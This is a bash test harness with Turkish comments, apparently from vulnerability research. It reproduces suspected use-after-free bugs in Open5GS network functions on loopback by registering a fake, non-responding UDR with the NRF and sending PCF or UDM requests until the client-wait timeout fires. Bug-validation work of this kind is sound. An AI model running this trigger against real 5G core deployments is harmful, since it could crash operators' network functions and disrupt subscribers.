#!/usr/bin/env bash
# 5GENT — varyant analizinin bulduğu havuz-UAF adaylarını CANLI tetikleme.
#
# Aday yol: NF bir alt NF'ye (UDR) SBI isteği gönderir, cevap gelmez,
# OGS_TIMER_SBI_CLIENT_WAIT dolar -> *-sm.c içinde ogs_sbi_xact_remove(sbi_xact)
# çağrılır ve hemen ardından sbi_xact-> okunur.
#
# Düzen (hepsi yerel loopback, izole sandbox):
#   gerçek NRF (127.0.0.10)  +  gerçek hedef NF (PCF 127.0.0.13 / UDM 127.0.0.12)
#   sahte UDR: NRF'ye gerçek NFProfile ile kaydolur, 127.0.0.30:7777'de TCP
#   bağlantısını kabul eder ama HİÇ cevap vermez (sessiz eş).
# Tetik: hedef NF'ye UDR gerektiren bir istek; istemci erken kopar.
#
# Kullanım: dinamik_dogrula.sh pcf|udm
set -uo pipefail
HEDEF="${1:?pcf veya udm}"
BIN=/home/claude/fivegent-canli/open5gs-asan-build/open5gs/build-asan/src
KONF=/work/5gent/fivegent/hat/hedefler/open5gs_canli_kampanya/configs
DIZ="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/dinamik_loglar"
mkdir -p "$DIZ"
rm -f "${DIZ:?}/${HEDEF}"-*.log
for ip in 127.0.0.10 127.0.0.12 127.0.0.13 127.0.0.30; do ip addr add "$ip/8" dev lo 2>/dev/null || true; done
export ASAN_OPTIONS=${ASAN_EK:-}detect_leaks=0:halt_on_error=1
# İsteğe bağlı: hedef NF'ye çalışma zamanında hata enjeksiyonu (FI_FUNC/FI_NTH)
FI_ON=()
if [ -n "${FI_FUNC:-}" ]; then FI_ON=(env LD_PRELOAD=/home/claude/fivegent-canli/hata_enjekte.so); echo "hata enjeksiyonu: $FI_FUNC #$FI_NTH"; fi

PIDS=()
temizle() { for p in "${PIDS[@]}"; do kill "$p" 2>/dev/null; done; sleep 1; for p in "${PIDS[@]}"; do kill -9 "$p" 2>/dev/null; done; }
trap temizle EXIT

"$BIN/nrf/open5gs-nrfd" -c "$KONF/nrf.yaml" > "$DIZ/$HEDEF-nrf.log" 2>&1 & PIDS+=($!)
sleep 2

# sessiz eş: kabul et, oku, asla yazma
python3 -c '
import socket, threading, time
s = socket.socket(); s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind(("127.0.0.30", 7777)); s.listen(16)
conns = []
while True:
    c, _ = s.accept(); conns.append(c)
' > "$DIZ/$HEDEF-sessiz-es.log" 2>&1 & PIDS+=($!)

UDR_ID=11111111-2222-3333-4444-555555555555
curl -s --http2-prior-knowledge -X PUT \
  "http://127.0.0.10:7777/nnrf-nfm/v1/nf-instances/$UDR_ID" \
  -H 'Content-Type: application/json' -d '{
  "nfInstanceId":"'"$UDR_ID"'","nfType":"UDR","nfStatus":"REGISTERED",
  "heartBeatTimer":600,"ipv4Addresses":["127.0.0.30"],
  "plmnList":[{"mcc":"999","mnc":"70"}],
  "nfServices":[{"serviceInstanceId":"udr-dr-1","serviceName":"nudr-dr",
    "versions":[{"apiVersionInUri":"v1","apiFullVersion":"1.0.0"}],
    "scheme":"http","nfServiceStatus":"REGISTERED",
    "ipEndPoints":[{"ipv4Address":"127.0.0.30","port":7777}]}]}' \
  -o "$DIZ/$HEDEF-udr-kayit.json" -w "sahte UDR kaydi HTTP %{http_code}\n"

if [ "$HEDEF" = pcf ]; then
  "${FI_ON[@]}" "$BIN/pcf/open5gs-pcfd" -c "$KONF/pcf.yaml" > "$DIZ/pcf-hedef.log" 2>&1 & PIDS+=($!)
  sleep 3
  curl -s --http2-prior-knowledge --max-time 3 -X POST \
    "http://127.0.0.13:7777/npcf-am-policy-control/v1/policies" \
    -H 'Content-Type: application/json' -d '{
    "notificationUri":"http://127.0.0.5:7777/namf-callback/v1/imsi-999700000000001/am-policy-notify",
    "supi":"imsi-999700000000001","suppFeat":"4000000",
    "servingPlmn":{"mcc":"999","mnc":"70"},
    "guami":{"plmnId":{"mcc":"999","mnc":"70"},"amfId":"020040"}}' \
    -w "PCF istegi HTTP %{http_code}\n" ; echo "(istemci koptu/bitti)"
else
  "${FI_ON[@]}" "$BIN/udm/open5gs-udmd" -c "$KONF/udm.yaml" > "$DIZ/udm-hedef.log" 2>&1 & PIDS+=($!)
  sleep 3
  curl -s --http2-prior-knowledge --max-time 3 -X POST \
    "http://127.0.0.12:7777/nudm-ueau/v1/imsi-999700000000001/security-information/generate-auth-data" \
    -H 'Content-Type: application/json' -d '{
    "servingNetworkName":"5G:mnc070.mcc999.3gppnetwork.org",
    "ausfInstanceId":"aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee"}' \
    -w "UDM istegi HTTP %{http_code}\n" ; echo "(istemci koptu/bitti)"
fi

echo "zaman asimi bekleniyor (varsayilan istemci bekleme 10 sn)..."
sleep 14
L="$DIZ/$HEDEF-hedef.log"
echo "=== hedef NF: SBI/zaman asimi satirlari ==="
grep -aE "Cannot receive|has already been removed|nudr|ERROR|FATAL" "$L" | tail -15
echo "=== ASan ==="
grep -a -A25 "ERROR: AddressSanitizer" "$L" | head -45 || echo "ASan raporu yok"
